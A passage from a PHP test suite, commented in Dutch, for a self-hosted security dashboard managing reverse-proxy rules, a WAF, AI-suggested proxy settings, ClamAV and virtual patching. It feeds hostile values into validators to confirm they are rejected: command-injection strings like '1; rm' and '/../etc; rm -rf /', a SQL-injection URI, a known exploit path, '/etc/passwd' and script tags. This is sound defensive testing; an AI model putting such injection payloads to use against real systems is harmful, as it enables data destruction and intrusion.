ok(in_array("0\tproxysite\tblog.example.nl\tpaths\t/ghost,/ghost/api/admin\tstrict\t0", $lines, true) && !preg_grep('/portainer/', $lines), 'proxy: eigen beleid gaat mee; een site die uit staat niet');
// Het kenmerk is hetzelfde als wat de agent uitrekent (sha1 van de regels proxylan en proxysite)
$agentHash = substr(sha1(implode("\n", array_values(array_filter($lines, static fn($l) => preg_match("/^0\t(proxylan|proxysite)\t/", $l)))) . "\n"), 0, 12);
ok(ProxyGuard::hash($pxh) === $agentHash, 'proxy: RzSense en de agent rekenen hetzelfde kenmerk uit (doorgevoerd of niet)');
$rep = ProxyGuard::report($pxh);
ProxyGuard::fromAgent($pxHost, ['proxy' => ['kind' => 'swag', 'hook' => 1, 'state' => 'ok', 'applied' => $agentHash, 'sites' => $rep['sites']]]);
$ov = array_column(ProxyGuard::overview()['servers'], null, 'id')[$pxh];
ok($ov['role'] && $ov['in_sync'] && $ov['report']['state'] === 'ok', 'proxy: overzicht ziet dat het beleid is doorgevoerd');
ok((int) q("SELECT COUNT(*) FROM host_actions WHERE host_id = ? AND module = 'proxy'", [$pxh])->fetchColumn() >= 3, 'proxy: rol, wijzigingen en doorvoeren staan in het logboek');
ProxyGuard::setRole($pxh, false, 'test');
ok(ProxyGuard::agentLines($pxh) === ["0\tproxy\toff"], 'proxy: rol uit terwijl de koppeling nog staat = de agent ruimt op');
ok(ProxyGuard::cleanPaths('/admin,/admin /x') === '/admin,/x' && ProxyGuard::cleanPaths('/a /b') === '/a,/b' && ProxyGuard::cleanPaths('/a b') === null && ProxyGuard::cleanPaths('admin') === null
    && ProxyGuard::validNet('10.0.0.0/8') && !ProxyGuard::validNet('10.0.0.0/40') && ProxyGuard::validSite('nextcloud.*') && !ProxyGuard::validSite('a b'), 'proxy: controles op paden, netwerken en sitenamen');
save_setting('trusted_networks', $oldNets);
save_setting('proxy_on', '0');
q('DELETE FROM hosts WHERE id = ?', [$pxh]);
q('DELETE FROM proxy_sites WHERE host_id = ?', [$pxh]);

section('WAF op de reverse proxy (1.255.0)');
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('waf-host', '127.0.0.1', 'agent', '1.98.0')");
$wh = (int) db()->lastInsertId();
$wHost = q('SELECT * FROM hosts WHERE id = ?', [$wh])->fetch();
$oldNets = (string) setting('trusted_networks', '');
save_setting('trusted_networks', '192.168.1.0/24');
ProxyGuard::fromAgent($wHost, ['proxy' => ['kind' => 'swag', 'hook' => 1, 'state' => 'ok', 'sites' => [
    ['name' => 'nextcloud.*', 'names' => ['nextcloud.*']], ['name' => 'blog.example.nl', 'names' => ['blog.example.nl']]]]]);
ProxyGuard::setRole($wh, true, 'test');
save_setting('proxy_on', '1');
save_setting('waf_on', '0');
ok(!preg_grep("/^0\twaf\t/", ProxyGuard::agentLines($wh)) && Waf::agentLines($wh) === [], 'WAF: uit = geen regels (en niets te ruimen)');
save_setting('waf_on', '1');
save_setting('waf_mode', 'sure');
ok(ProxyGuard::saveSite($wh, ['site' => 'nextcloud.*', 'enabled' => 1, 'lan_mode' => 'off', 'rate' => 'normal', 'bots' => 1, 'waf' => 'detect', 'waf_except' => '942100, rm -rf'], 'test') === null
    && Waf::addException($wh, 'blog.example.nl', 'crowdsecurity/vpatch-CVE-2017-9841', 'test') === null && is_string(Waf::addException($wh, 'blog.example.nl', '1; rm', 'test')), 'WAF: per site alleen melden, uitzonderingen (ongeldige geweigerd)');
$wl = Waf::agentLines($wh);
ok($wl[0] === "0\twaf\ton\tsure\t0" && in_array("0\twafsite\tnextcloud.*\tdetect", $wl, true) && in_array("0\twafex\tnextcloud.*\t942100", $wl, true)
    && in_array("0\twafex\tblog.example.nl\tcrowdsecurity/vpatch-CVE-2017-9841", $wl, true) && !preg_grep('/rm/', $wl), 'WAF: regels voor de agent (slider, per site, uitzonderingen)');
ok(Waf::wouldBlock('sure', 'inherit', true) && !Waf::wouldBlock('sure', 'inherit', false) && Waf::wouldBlock('strict', 'inherit', false) && !Waf::wouldBlock('strict', 'detect', true) && !Waf::wouldBlock('detect', 'inherit', true),
    'WAF: wat tegengehouden wordt volgt de slider en de site');
$alerts = [
    ['id' => 11, 'scenario' => 'crowdsecurity/vpatch-CVE-2017-9841', 'source' => ['ip' => '198.51.100.7'], 'created_at' => gmdate('Y-m-d\TH:i:s\Z', time() - 86400),
        'events' => [['meta' => [['key' => 'target_uri', 'value' => '/vendor/x/eval-stdin.php'], ['key' => 'target_host', 'value' => 'blog.example.nl']]]]],
    ['id' => 12, 'scenario' => 'crowdsecurity/crowdsec-appsec-outofband', 'source' => ['ip' => '198.51.100.8'],
        'events' => [['meta' => [['key' => 'target_uri', 'value' => "/?q=1' OR 1=1"], ['key' => 'target_host', 'value' => 'nextcloud.example.nl'], ['key' => 'rule_name', 'value' => '942100']]]]],
    ['id' => 13, 'scenario' => 'x', 'source' => ['ip' => '192.168.1.20'], 'events' => []],
    ['id' => 14, 'scenario' => 'x', 'source' => ['ip' => Waf::TEST_IP], 'events' => []],
];
Waf::fromAgent($wHost, ['waf' => ['state' => 'ok', 'running' => 1, 'bouncer' => 'active', 'mode' => 'sure', 'test' => 'ok', 'alerts' => base64_encode(json_encode($alerts))]]);
Waf::fromAgent($wHost, ['waf' => ['state' => 'ok', 'running' => 1, 'bouncer' => 'active', 'mode' => 'sure', 'test' => 'ok', 'alerts' => base64_encode(json_encode($alerts))]]);   // tweede keer: niets dubbel
$ev = array_column(Waf::recent($wh), null, 'ip');
ok(count($ev) === 2 && $ev['198.51.100.7']['blocked'] && $ev['198.51.100.7']['vpatch'] && $ev['198.51.100.7']['site'] === 'blog.example.nl'
    && !$ev['198.51.100.8']['blocked'] && $ev['198.51.100.8']['site'] === 'nextcloud.*', 'WAF: meldingen één keer, bij de juiste site (ook app.*), tegengehouden volgens slider en site; eigen netwerk en zelftest overgeslagen');
// 1.369.6: welke regels SWAG nog mist: alleen bekende namen, nooit iets anders
Waf::fromAgent($wHost, ['waf' => ['state' => 'waiting', 'running' => 1, 'bouncer' => 'none', 'mode' => 'sure', 'test' => 'ok', 'swag_seen' => 1,
    'swag_need' => 'DOCKER_MODS,CROWDSEC_APPSEC_URL,GEHEIM=abc,<script>']]);
$wSw = Waf::status($wh);
ok($wSw['swag_seen'] === true && $wSw['swag_need'] === ['DOCKER_MODS', 'CROWDSEC_APPSEC_URL'], 'WAF: wat SWAG nog mist (alleen de bekende namen)');
Waf::fromAgent($wHost, ['waf' => ['state' => 'ok', 'running' => 1, 'bouncer' => 'active', 'mode' => 'sure', 'test' => 'ok']]);
$st = Waf::stats($wh);
ok($st['blog.example.nl']['blocked'] === 1 && $st['nextcloud.*']['seen'] === 1 && $st['nextcloud.*']['blocked'] === 0, 'WAF: tellingen per site');
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'web_attack'", [$wh])->fetchColumn() >= (Ids::enabled() ? 2 : 0), 'WAF: meldingen worden IDS-incidenten (als het IDS aan staat)');
$ov = array_column(ProxyGuard::overview()['servers'], null, 'id')[$wh];
ok($ov['waf']['state'] === 'ok' && isset($ov['waf_stats']['blog.example.nl']) && count($ov['waf_rules']) >= 1 && $ov['waf_rules'][0]['n'] >= 1, 'WAF: per regel in het overzicht van de pagina');
save_setting('waf_on', '0');
ok(Waf::agentLines($wh) === ["0\twaf\toff\tsure\t0"], 'WAF: uitgezet terwijl hij draait = de agent haalt de container weg');
save_setting('trusted_networks', $oldNets);
save_setting('proxy_on', '0');
q('DELETE FROM waf_events WHERE host_id = ?', [$wh]);
q('DELETE FROM proxy_sites WHERE host_id = ?', [$wh]);
q('DELETE FROM hosts WHERE id = ?', [$wh]);

section('AI-advies voor de reverse proxy (1.256.0)');
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('pxa-host', '127.0.0.1', 'agent', '1.98.0')");
$ph = (int) db()->lastInsertId();
$pHost = q('SELECT * FROM hosts WHERE id = ?', [$ph])->fetch();
$keep = [];
foreach (['proxy_on', 'proxy_ai_on', 'proxy_ai_auto', 'ai_on', 'ai_provider', 'ai_ollama_model', 'waf_on'] as $k) {
    $keep[$k] = setting($k, null);
}
save_setting('proxy_on', '1');
ProxyGuard::setRole($ph, true, 'test');
ProxyGuard::fromAgent($pHost, ['proxy' => ['kind' => 'swag', 'hook' => 1, 'state' => 'ok', 'sites' => [
    ['name' => 'portainer.geheim-domein.nl', 'names' => ['portainer.geheim-domein.nl'], 'up' => 'portainer:9000', 'file' => 'portainer.subdomain.conf'],
    ['name' => 'nextcloud.*', 'names' => ['nextcloud.*', 'cloud.geheim-domein.nl'], 'up' => '10.0.0.5:443', 'file' => 'nextcloud.subdomain.conf'],
    ['name' => 'blog.geheim-domein.nl', 'names' => ['blog.geheim-domein.nl'], 'up' => 'wordpress:80', 'file' => 'blog.subdomain.conf']]]]);
$ctx = ProxyAdvice::aiContext($ph)['text'];
ok(!str_contains($ctx, 'geheim-domein') && str_contains($ctx, ProxyAdvice::code('nextcloud.*')) && str_contains($ctx, 'naam: nextcloud, cloud') && str_contains($ctx, 'app erachter: portainer'),
    'AI-proxy: de AI ziet codes en het eerste deel van de naam, nooit het domein');
$cP = ProxyAdvice::code('portainer.geheim-domein.nl');
$cN = ProxyAdvice::code('nextcloud.*');
$cB = ProxyAdvice::code('blog.geheim-domein.nl');
$answer = "Hier is het advies:\n```json\n" . json_encode(['summary' => 'Portainer dicht, WordPress-admin alleen thuis.', 'sites' => [
    ['id' => $cP, 'lan_mode' => 'site', 'lan_paths' => [], 'rate' => 'normal', 'bots' => true, 'waf' => 'inherit', 'reason' => 'Beheerprogramma <script>x</script>'],
    ['id' => $cB, 'lan_mode' => 'paths', 'lan_paths' => ['/wp-admin', '/wp-login.php'], 'rate' => 'strict', 'bots' => true, 'waf' => 'inherit', 'reason' => 'WordPress'],
    ['id' => $cN, 'lan_mode' => 'paths', 'lan_paths' => ['/../etc; rm -rf /'], 'rate' => 'normal', 'bots' => true, 'waf' => 'detect', 'reason' => 'kwaadaardig pad'],
    ['id' => 'Sxxxxxx', 'lan_mode' => 'site', 'lan_paths' => [], 'rate' => 'off', 'bots' => false, 'waf' => 'off', 'reason' => 'bestaat niet'],
    ['id' => $cP, 'lan_mode' => 'everything', 'rate' => 'normal', 'bots' => true, 'waf' => 'inherit']]]) . "\n```";
$parsed = ProxyAdvice::parse($answer, ProxyGuard::sites($ph));
ok($parsed !== null && count($parsed['sites']) === 2 && isset($parsed['sites']['portainer.geheim-domein.nl'], $parsed['sites']['blog.geheim-domein.nl'])
    && $parsed['sites']['blog.geheim-domein.nl']['lan_paths'] === '/wp-admin,/wp-login.php' && !str_contains($parsed['sites']['portainer.geheim-domein.nl']['reason'], '<'),
    'AI-proxy: alleen geldige waarden voor bekende sites (ongeldig pad, onbekende site en onbekende keuze vallen weg)');
ok(ProxyAdvice::parse('geen json', []) === null && ProxyAdvice::parse('{"sites": "x"}', []) === null, 'AI-proxy: onbruikbaar antwoord = niets');
// Zelf beheren: voorstellen, niets veranderd
save_setting('proxy_ai_auto', '0');
ProxyGuard::saveSite($ph, ['site' => 'blog.geheim-domein.nl', 'enabled' => 1, 'lan_mode' => 'off', 'rate' => 'off', 'bots' => 1], 'beheerder');
ProxyGuard::saveSite($ph, ['site' => 'portainer.geheim-domein.nl', 'enabled' => 1, 'lan_mode' => 'off', 'rate' => 'normal', 'bots' => 1], 'beheerder');
$hashBefore = ProxyGuard::hash($ph);
q("INSERT INTO ai_advice (kind, ref_id, host_id, status, provider, model, answer, created_at, done_at) VALUES ('proxy', ?, ?, 'done', 'ollama', 'test', ?, NOW(), NOW())", [$ph, $ph, $answer]);
$aid = (int) db()->lastInsertId();
ProxyAdvice::fromAi(['id' => $aid, 'ref_id' => $ph, 'answer' => $answer, 'auto' => 1]);
$state = ProxyAdvice::state($ph);
$items = (array) $state['items'];
ok(ProxyGuard::hash($ph) === $hashBefore && $items['portainer.geheim-domein.nl']['status'] === 'new' && $items['blog.geheim-domein.nl']['status'] === 'new'
    && $state['last']['summary'] === 'Portainer dicht, WordPress-admin alleen thuis.' && !isset($items['nextcloud.*']), 'AI-proxy: Zelf beheren = voorstellen staan klaar, het beleid blijft gelijk');
ok(ProxyAdvice::apply($ph, 'portainer.geheim-domein.nl', 'beheerder') === null && ProxyAdvice::dismiss($ph, 'blog.geheim-domein.nl', 'beheerder'), 'AI-proxy: toepassen en negeren per site');
$sites = array_column(ProxyGuard::sites($ph), null, 'site');
ok($sites['portainer.geheim-domein.nl']['lan_mode'] === 'site' && $sites['portainer.geheim-domein.nl']['source'] === 'ai' && $sites['blog.geheim-domein.nl']['lan_mode'] === 'off'
    && in_array("0\tproxysite\tportainer.geheim-domein.nl\tsite\t-\tnormal\t1", ProxyGuard::agentLines($ph), true), 'AI-proxy: toegepast gaat naar de agent; genegeerd blijft zoals het was');
// Automatisch: alleen sites die de beheerder niet zelf instelde
save_setting('proxy_ai_auto', '1');
ProxyAdvice::fromAi(['id' => $aid, 'ref_id' => $ph, 'answer' => $answer, 'auto' => 1]);
$sites = array_column(ProxyGuard::sites($ph), null, 'site');
ok($sites['blog.geheim-domein.nl']['lan_mode'] === 'off' && $sites['blog.geheim-domein.nl']['source'] === 'user', 'AI-proxy: Automatisch laat zelf ingestelde sites met rust');
ProxyGuard::resetSite($ph, 'blog.geheim-domein.nl', 'beheerder');
ProxyAdvice::fromAi(['id' => $aid, 'ref_id' => $ph, 'answer' => $answer, 'auto' => 1]);
$sites = array_column(ProxyGuard::sites($ph), null, 'site');
ok($sites['blog.geheim-domein.nl']['lan_mode'] === 'paths' && $sites['blog.geheim-domein.nl']['rate'] === 'strict' && $sites['blog.geheim-domein.nl']['source'] === 'ai',
    'AI-proxy: Automatisch past de rest meteen toe');
ProxyGuard::saveSite($ph, ['site' => 'blog.geheim-domein.nl', 'enabled' => 1, 'lan_mode' => 'off', 'rate' => 'normal', 'bots' => 1], 'beheerder');
ok(array_column(ProxyGuard::sites($ph), null, 'site')['blog.geheim-domein.nl']['source'] === 'user', 'AI-proxy: zelf wijzigen maakt de site weer van jou');
// Vanzelf vragen: één keer per verandering, niet als het uit staat
save_setting('ai_on', '1');
save_setting('ai_provider', 'ollama');
save_setting('ai_ollama_model', 'test-model');
save_setting('proxy_ai_on', '0');
q("DELETE FROM ai_advice WHERE kind = 'proxy' AND ref_id = ?", [$ph]);
ProxyAdvice::cron();
$cnt = static fn() => (int) q("SELECT COUNT(*) FROM ai_advice WHERE kind = 'proxy' AND ref_id = ?", [$ph])->fetchColumn();
$off = $cnt();
save_setting('proxy_ai_on', '1');
ProxyAdvice::cron();
$one = $cnt();
ProxyAdvice::cron();
ok($off === 0 && $one === 1 && $cnt() === 1, 'AI-proxy: vanzelf vragen alleen als het aan staat, en één keer');
ok(ProxyGuard::overview()['ai']['on'] === true && isset(array_column(ProxyGuard::overview()['servers'], null, 'id')[$ph]['ai']['items']), 'AI-proxy: in het overzicht');
q("DELETE FROM ai_advice WHERE kind = 'proxy' AND ref_id = ?", [$ph]);
foreach ($keep as $k => $v) {
    $v === null ? q('DELETE FROM settings WHERE name = ?', [$k]) : save_setting($k, (string) $v);
}
q('DELETE FROM proxy_advice WHERE host_id = ?', [$ph]);
q('DELETE FROM proxy_sites WHERE host_id = ?', [$ph]);
q('DELETE FROM hosts WHERE id = ?', [$ph]);

section('ClamAV op de reverse proxy (1.257.0)');
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('av-host', '127.0.0.1', 'agent', '1.99.0')");
$vh = (int) db()->lastInsertId();
$vHost = q('SELECT * FROM hosts WHERE id = ?', [$vh])->fetch();
$vkeep = [];
foreach (['proxy_on', 'av_on', 'av_notify', 'av_move'] as $k) {
    $vkeep[$k] = setting($k, null);
}
save_setting('proxy_on', '1');
save_setting('av_on', '0');
ok(Av::agentLines($vh) === [], 'ClamAV: uit en nooit aan geweest = geen regels');
ok(is_string(Av::addDir($vh, '/srv/data', '', 'test')), 'ClamAV: alleen op de server met de rol');
ProxyGuard::setRole($vh, true, 'test');
ProxyGuard::fromAgent($vHost, ['proxy' => ['kind' => 'swag', 'hook' => 1, 'state' => 'ok', 'sites' => [['name' => 'nextcloud.*', 'names' => ['nextcloud.*'], 'up' => 'nextcloud:443']]]]);
ok(Av::addDir($vh, '/srv/nextcloud/data/', 'nextcloud.*', 'test') === null && is_string(Av::addDir($vh, '/etc/ssl', '', 'test')) && is_string(Av::addDir($vh, '/srv/../etc', '', 'test'))
    && is_string(Av::addDir($vh, 'srv/x', '', 'test')) && is_string(Av::addDir($vh, '/var/lib/rzsense-clamav/q', '', 'test')), 'ClamAV: mappen gecontroleerd (systeemmap, .., relatief, eigen map geweigerd)');
save_setting('av_on', '1');
save_setting('av_notify', '1');
save_setting('av_move', '0');
$vl = Av::agentLines($vh);
ok($vl === ["0\tav\ton\t1\t0", "0\tavdir\t/srv/nextcloud/data"], 'ClamAV: regels voor de agent (schakelaars en mappen)');
Av::fullScan($vh, 'test');
ok((bool) preg_grep("/^0\tavfull\t\\d{14}-[0-9a-f]{4}$/", Av::agentLines($vh)), 'ClamAV: volledige scan gaat mee naar de agent');
$fullId = (string) q("SELECT value FROM agent_data WHERE host_id = ? AND metric = 'av_full'", [$vh])->fetchColumn();
$sha = str_repeat('a', 64);
$rep = ['state' => 'ok', 'mem' => 3000, 'sigs' => 'ClamAV 1.4.1/27470', 'new' => 4, 'full' => 'done', 'full_id' => $fullId,
    'dirs' => [['p' => '/srv/nextcloud/data', 'ok' => 1]], 'suggest' => [['c' => 'nextcloud', 'p' => '/srv/nextcloud/apps'], ['c' => 'x', 'p' => '/etc/passwd']],
    'found' => [['p' => '/srv/nextcloud/data/u/evil.php', 'sig' => 'Php.Webshell<script>', 'sha' => $sha, 'size' => 12, 'qid' => '20261114120000-0a0b0c0d', 'moved' => 1],
        ['p' => '/srv/nextcloud/data/u/x.doc', 'sig' => 'Doc.Macro', 'sha' => str_repeat('b', 64), 'size' => 5, 'qid' => '', 'moved' => 0]],
    'quarantine' => [['qid' => '20261114120000-0a0b0c0d', 'p' => '/srv/nextcloud/data/u/evil.php', 'sig' => 'Php.Webshell', 'size' => 12, 'at' => 1]], 'ops' => []];
Av::fromAgent($vHost, ['av' => $rep]);
Av::fromAgent($vHost, ['av' => $rep]);   // tweede keer: niets dubbel
$ov = Av::overview($vh, ProxyGuard::sites($vh));
$evs = array_column($ov['events'], null, 'path');
ok(count($ov['events']) === 2 && $evs['/srv/nextcloud/data/u/evil.php']['status'] === 'quarantined' && $evs['/srv/nextcloud/data/u/evil.php']['sig'] === 'Php.Webshellscript'
    && $evs['/srv/nextcloud/data/u/x.doc']['status'] === 'found', 'ClamAV: vondsten één keer opgeslagen (quarantaine of alleen gemeld), handtekening opgeschoond');
ok($ov['state'] === 'ok' && $ov['dirs'][0]['ok'] === true && $ov['dirs'][0]['site'] === 'nextcloud.*' && count($ov['suggest']) === 1 && $ov['suggest'][0]['site'] === 'nextcloud.*'
    && $ov['full'] === 'done' && $ov['quarantine'] === 1, 'ClamAV: overzicht met mappen, voorstellen bij de juiste site (systeemmap eruit), scan klaar');
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'malware'", [$vh])->fetchColumn() === (Ids::enabled() ? 2 : 0), 'ClamAV: Melden aan = IDS-incident per vondst');
$eid = $evs['/srv/nextcloud/data/u/evil.php']['id'];
// 1.267.0: de vondst hoort bij het incident (Terugzetten/Weghalen in het venster bij IDS)
$fi = Av::forIncident(['type' => 'malware', 'host_id' => $vh, 'detail' => '/srv/nextcloud/data/u/evil.php · x']);
ok($fi !== null && $fi['id'] === $eid && $fi['status'] === 'quarantined' && Av::forIncident(['type' => 'web_attack', 'host_id' => $vh, 'detail' => '']) === null,
    'ClamAV: vondst gevonden bij het incident (alleen bij Malware gevonden)');
ok(Av::op($eid, 'restore', 'test') === null && is_string(Av::op($evs['/srv/nextcloud/data/u/x.doc']['id'], 'delete', 'test'))
    && in_array("0\tavrestore\t20261114120000-0a0b0c0d", Av::agentLines($vh), true), 'ClamAV: terugzetten gaat naar de agent; alleen voor wat in quarantaine staat');
Av::fromAgent($vHost, ['av' => ['state' => 'ok', 'ops' => [['qid' => '20261114120000-0a0b0c0d', 'op' => 'restore', 'ok' => 1, 'msg' => 'teruggezet']]] + $rep]);
ok(q('SELECT status FROM av_events WHERE id = ?', [$eid])->fetchColumn() === 'restored' && !preg_grep('/avrestore/', Av::agentLines($vh)), 'ClamAV: na de agent teruggezet, verzoek weg');
save_setting('av_notify', '0');
Av::fromAgent($vHost, ['av' => ['found' => [['p' => '/srv/nextcloud/data/y.exe', 'sig' => 'Win.Trojan', 'sha' => str_repeat('c', 64), 'size' => 1, 'qid' => '', 'moved' => 0]]] + $rep]);
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'malware'", [$vh])->fetchColumn() === (Ids::enabled() ? 2 : 0), 'ClamAV: Melden uit = geen incident (wel in de lijst)');
save_setting('av_on', '0');
ok(Av::agentLines($vh) === ["0\tav\toff\t0\t0"], 'ClamAV: uitgezet = de agent haalt de container weg');
foreach ($vkeep as $k => $v) {
    $v === null ? q('DELETE FROM settings WHERE name = ?', [$k]) : save_setting($k, (string) $v);
}
q('DELETE FROM av_events WHERE host_id = ?', [$vh]);
q('DELETE FROM av_dirs WHERE host_id = ?', [$vh]);
q('DELETE FROM hosts WHERE id = ?', [$vh]);

section('Virtual patching en score per site (1.258.0)');
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('vp-host', '127.0.0.1', 'agent', '1.99.3')");
$ph2 = (int) db()->lastInsertId();
$pH2 = q('SELECT * FROM hosts WHERE id = ?', [$ph2])->fetch();
$vpkeep = [];
foreach (['proxy_on', 'waf_on', 'waf_mode', 'av_on', 'proxy_def_lan'] as $k) {
    $vpkeep[$k] = setting($k, null);
}
save_setting('proxy_on', '1');
save_setting('proxy_def_lan', '1');
ProxyGuard::setRole($ph2, true, 'test');
ProxyGuard::fromAgent($pH2, ['proxy' => ['kind' => 'swag', 'hook' => 1, 'state' => 'ok', 'sites' => [
    ['name' => 'blog.*', 'names' => ['blog.*'], 'up' => 'wordpress:80'], ['name' => 'portainer.*', 'names' => ['portainer.*'], 'up' => 'portainer:9000'],
    ['name' => 'files.*', 'names' => ['files.*'], 'up' => 'nextcloud:443']]]]);
ok(VPatch::add($ph2, 'blog.*', '/xmlrpc.php', 30, 'test', 'known', 'test') === null && VPatch::add($ph2, '*', '/.env', 0, '', 'user', 'test') === null
    && is_string(VPatch::add($ph2, 'blog.*', '/../etc', 30, '', 'user', 'test')) && is_string(VPatch::add($ph2, 'blog.*', '/', 30, '', 'user', 'test'))
    && is_string(VPatch::add($ph2, 'blog.*', '/x y', 30, '', 'user', 'test')), 'virtual patching: geldige paden dicht, ongeldige (.., /, spatie) geweigerd');
ok(!preg_grep('/proxyblock/', ProxyGuard::agentLines($ph2)), 'virtual patching: een oudere agent krijgt de regels niet (kenmerk blijft kloppen)');
q("UPDATE hosts SET agent_version = '1.100.0' WHERE id = ?", [$ph2]);
$pl = ProxyGuard::agentLines($ph2);
ok(in_array("0\tproxyblock\t*\t/.env", $pl, true) && in_array("0\tproxyblock\tblog.*\t/xmlrpc.php", $pl, true)
    && array_search("0\tproxyblock\t*\t/.env", $pl, true) > max(array_keys(preg_grep('/proxysite/', $pl))), 'virtual patching: regels naar de agent, na de sites');
$h1 = ProxyGuard::hash($ph2);
q("UPDATE proxy_vpatch SET expires_at = NOW() - INTERVAL 1 MINUTE WHERE host_id = ? AND path = '/xmlrpc.php'", [$ph2]);
ok(!in_array("0\tproxyblock\tblog.*\t/xmlrpc.php", ProxyGuard::agentLines($ph2), true) && ProxyGuard::hash($ph2) !== $h1, 'virtual patching: verlopen = weer open (en de agent ziet de wijziging)');
$vpid = (int) q("SELECT id FROM proxy_vpatch WHERE host_id = ? AND path = '/xmlrpc.php'", [$ph2])->fetchColumn();
VPatch::extend($vpid, 30, 'test');
ok(in_array("0\tproxyblock\tblog.*\t/xmlrpc.php", ProxyGuard::agentLines($ph2), true), 'virtual patching: verlengen');
// Voorstellen: uit de WAF (misbruik van een bekend lek) en de bekende lijst, niet wat al dicht is
q("INSERT INTO waf_events (host_id, cs_id, at, ip, site, uri, rules, vpatch, blocked) VALUES (?, 1, NOW(), '198.51.100.9', 'files.*', '/vendor/phpunit/src/eval-stdin.php?x=1', 'crowdsecurity/vpatch-CVE-2017-9841', 1, 0)", [$ph2]);
$vo = VPatch::overview($ph2, ProxyGuard::sites($ph2));
$sk = array_map(static fn($x) => $x['site'] . ' ' . $x['path'], $vo['suggest']);
ok(in_array('files.* /vendor/phpunit/src/eval-stdin.php', $sk, true) && in_array('* /.git', $sk, true) && !in_array('* /.env', $sk, true) && !in_array('blog.* /xmlrpc.php', $sk, true),
    'virtual patching: voorstellen uit de WAF en de bekende lijst; wat al dicht is niet');
// Score
save_setting('waf_on', '1');
save_setting('waf_mode', 'sure');
save_setting('av_on', '0');
$sc = array_column(ProxyGuard::overview()['servers'], null, 'id')[$ph2];
$byS = array_column($sc['sites'], null, 'site');
ok($byS['portainer.*']['score']['n'] === 25 + 10 + 10 + 22 + 15 + 15 && $byS['portainer.*']['score']['grade'] === 'A', 'score: beheerprogramma alleen LAN = A');
ok($byS['files.*']['score']['n'] < $byS['blog.*']['score']['n'] && (bool) array_filter($byS['files.*']['score']['parts'], static fn($p) => $p['k'] === 'vuln' && $p['got'] === 0 && $p['tip'] !== ''),
    'score: open lek dat de WAF zag kost punten, met een tip');
VPatch::add($ph2, 'files.*', '/vendor/phpunit', 30, '', 'waf', 'test');
$byS = array_column(array_column(ProxyGuard::overview()['servers'], null, 'id')[$ph2]['sites'], null, 'site');
ok((bool) array_filter($byS['files.*']['score']['parts'], static fn($p) => $p['k'] === 'vuln' && $p['got'] === 15), 'score: dichtgezet = weer veilig');
ProxyGuard::saveSite($ph2, ['site' => 'portainer.*', 'enabled' => 1, 'lan_mode' => 'off', 'rate' => 'off', 'bots' => 0, 'waf' => 'off'], 'test');
$byS = array_column(array_column(ProxyGuard::overview()['servers'], null, 'id')[$ph2]['sites'], null, 'site');
ok($byS['portainer.*']['score']['grade'] === 'D', 'score: beheerprogramma open voor iedereen zonder bescherming = D');
VPatch::remove($vpid, 'test');
ok(!q('SELECT 1 FROM proxy_vpatch WHERE id = ?', [$vpid])->fetchColumn(), 'virtual patching: weer open');
foreach ($vpkeep as $k => $v) {
    $v === null ? q('DELETE FROM settings WHERE name = ?', [$k]) : save_setting($k, (string) $v);
}
q('DELETE FROM waf_events WHERE host_id = ?', [$ph2]);
q('DELETE FROM proxy_vpatch WHERE host_id = ?', [$ph2]);
q('DELETE FROM proxy_sites WHERE host_id = ?', [$ph2]);
q('DELETE FROM hosts WHERE id = ?', [$ph2]);

section('Advies voor alle velden van de reverse proxy (1.259.0)');
$fk = ['ai_on' => setting('ai_on', null)];
save_setting('ai_on', '0');
$f0 = ['servers' => 1, 'swag' => true, 'sites' => 3, 'admin' => 1, 'paths' => 1, 'mem' => 900, 'waf_days' => 3, 'waf_events' => 0, 'waf_sure' => 0, 'waf_strict' => 0, 'apps' => []];
$std = ProxyAdvice::standard($f0);
ok($std['waf_on']['value'] === true && $std['waf_mode']['value'] === 'detect' && $std['av_on']['value'] === false && $std['waf_share']['value'] === false
    && $std['proxy_ai_on']['value'] === false && $std['proxy_def_rate']['value'] === 'normal' && count($std) === count(ProxyAdvice::SET_FIELDS), 'advies: standaard (WAF eerst detecteren, ClamAV niet bij te weinig geheugen, AI uit)');
$std2 = ProxyAdvice::standard(['waf_days' => 20, 'mem' => null, 'swag' => false] + $f0);
ok($std2['waf_mode']['value'] === 'sure' && $std2['av_on']['value'] === true && $std2['waf_on']['value'] === false, 'advies: na 14 dagen alleen zeker; geheugen onbekend = ClamAV aan; geen SWAG = geen WAF');
$ans = 'Advies: ' . json_encode(['summary' => 'Goed zo.', 'fields' => ['waf_mode' => ['value' => 'strict', 'reason' => 'Weinig vals alarm <b>x</b>'], 'av_on' => ['value' => true, 'reason' => 'aan'],
    'proxy_def_rate' => ['value' => 'extreem', 'reason' => 'x'], 'proxy_on' => ['value' => 'ja', 'reason' => 'x'], 'waf_share' => ['value' => true, 'reason' => 'delen']]]);
$ps = ProxyAdvice::parseSet($ans, $std);
ok($ps['fields']['waf_mode'] === ['value' => 'strict', 'reason' => 'Weinig vals alarm x', 'source' => 'ai'] && $ps['fields']['waf_share']['value'] === true
    && $ps['fields']['av_on']['source'] === 'standard' && $ps['fields']['av_on']['value'] === false && $ps['fields']['proxy_def_rate']['value'] === 'normal'
    && $ps['fields']['proxy_on']['source'] === 'standard' && $ps['ai_fields'] === 2 && $ps['summary'] === 'Goed zo.',
    'advies: AI-antwoord gecontroleerd (ongeldig of onveilig = standaard, ClamAV niet aan bij te weinig geheugen, HTML eruit)');
ok(ProxyAdvice::parseSet('geen json', $std)['ai_fields'] === 0, 'advies: onbruikbaar AI-antwoord = alles standaard');
$fill = ProxyAdvice::fill(true, 'test');
ok($fill['source'] === 'standard' && str_contains($fill['note'], 'uit') && isset($fill['fields']['waf_mode']['current']) && is_array($fill['dirs']), 'advies: AI uit = standaardadvies met de huidige waarden erbij');
foreach ($fk as $k => $v) {
    $v === null ? q('DELETE FROM settings WHERE name = ?', [$k]) : save_setting($k, (string) $v);
}

section('Suricata op het proxynetwerk (1.260.0)');
q("INSERT INTO hosts (name, address, mode, agent_version) VALUES ('nids-host', '127.0.0.1', 'agent', '1.100.0')");
$nh = (int) db()->lastInsertId();
$nH = q('SELECT * FROM hosts WHERE id = ?', [$nh])->fetch();
$nk = [];
